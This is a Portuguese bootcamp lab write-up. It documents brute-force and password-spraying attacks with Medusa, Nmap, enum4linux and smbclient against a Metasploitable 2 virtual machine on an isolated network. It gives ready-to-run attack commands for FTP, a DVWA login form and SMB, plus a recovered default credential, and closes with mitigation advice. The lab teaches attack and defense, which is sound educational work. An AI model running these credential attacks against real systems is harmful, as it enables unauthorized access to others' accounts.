# 🔐 Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Este repositório documenta a resolução do desafio prático do bootcamp **Santander - Cibersegurança do Zero à Prática (DIO)**. O objetivo deste projeto é demonstrar, em um ambiente controlado e virtualizado, como ocorrem ataques de força bruta (*Brute Force*) e *Password Spraying* contra serviços vulneráveis e apresentar medidas eficazes de prevenção.

> ⚠️ **Aviso Ético e Legal:** Todos os testes, comandos e capturas deste projeto foram realizados exclusivamente em máquinas virtuais locais isoladas (*Metasploitable 2*), com finalidade estritamente educacional.

---

## 🛠️ Arquitetura do Laboratório

* **Virtualizador:** Oracle VirtualBox
* **Máquina Atacante:** Kali Linux (`192.168.56.XXX`)
* **Máquina Alvo (Vulnerável):** Metasploitable 2 (`192.168.56.101`)
* **Configuração de Rede:** Placa Exclusiva de Hospedeiro (*Host-Only Adapter*), garantindo isolamento total da rede externa.
* **Ferramentas Utilizadas:** `Medusa`, `Nmap`, `Enum4linux` e `Smbclient`.

---

## 📂 Criação das Wordlists

Para simular a exploração de credenciais fracas ou padrão de fábrica, foram criadas duas *wordlists* simples diretamente no terminal do Kali Linux:

```bash
# Criando a lista de usuários comuns
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt

# Criando a lista de senhas comuns
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt
```

---

## 🚀 Execução dos Testes Práticos

### 1. Reconhecimento e Varredura de Portas (Nmap)
Antes de iniciar o ataque, foi realizada uma varredura no alvo para identificar portas abertas e serviços ativos:

```bash
nmap -sV 192.168.56.101
```

### 2. Ataque de Força Bruta no Serviço FTP (Porta 21)
Com o serviço FTP identificado, utilizou-se o **Medusa** com 6 threads simultâneas (`-t 6`) para testar as combinações de usuários e senhas:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

* **Resultado Obtido:** Credenciais válidas descobertas com sucesso:
  `ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`

### 3. Automação de Tentativas em Formulário Web (DVWA)
Cenário de simulação de força bruta contra aplicação web (*Damn Vulnerable Web Application* hospedada no Metasploitable 2), validando respostas HTTP:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http -m DIR:/dvwa/vulnerabilities/brute/ -m FORM-DATA:"username=&password=&Login=Login" -m DENY-SIGNAL:"Username and/or password incorrect."
```


<img width="1366" height="768" alt="image" src="https://github.com/user-attachments/assets/51370421-ee49-4533-bfdb-b44326fafe29" />

### 4. Enumeração SMB e Password Spraying (Porta 445)
Para contornar políticas que bloqueiam uma conta após várias tentativas seguidas, aplica-se a técnica de *Password Spraying* (testar uma única senha comum contra vários usuários enumerados):

```bash
# Enumerando usuários do sistema via SMB
enum4linux -U 192.168.56.101

# Testando a senha 'msfadmin' contra a lista de usuários
medusa -h 192.168.56.101 -U users.txt -p msfadmin -M smbnt

# Validando o acesso ao compartilhamento SMB
smbclient -L //192.168.56.101 -U msfadmin
```

---

## 🛡️ Recomendações de Prevenção e Mitigação

Com base nas vulnerabilidades exploradas neste laboratório, as principais contramedidas para proteger ambientes reais são:

1. **Política de Senhas Fortes:** Exigir complexidade (letras maiúsculas, minúsculas, números e símbolos), comprimento mínimo de 12 caracteres e banir credenciais padrão (`admin`, `msfadmin`).
2. **Bloqueio de Conta e Rate Limiting:** Configurar limites de tentativas falhas por minuto/IP e aplicar atrasos progressivos (*backoff*) ou bloqueio temporário após falhas consecutivas.
3. **Autenticação Multifator (MFA/2FA):** Exigir um segundo fator de validação (aplicativo autenticador ou token) para impedir acesso indevido mesmo em caso de vazamento de senha.
4. **Uso de CAPTCHA:** Implementar desafios anti-automação em formulários de login web para bloquear ferramentas automatizadas como Medusa e Hydra.
5. **Substituição de Protocolos Legados:** Desativar serviços que trafegam credenciais em texto claro (como FTP na porta 21 e Telnet) e substituí-los por protocolos criptografados (SFTP e SSH com autenticação por chaves).
6. **Monitoramento Ativo (Fail2Ban / SIEM):** Utilizar ferramentas como o *Fail2Ban* para detectar múltiplas falhas de autenticação nos logs e bloquear automaticamente o IP atacante no firewall.
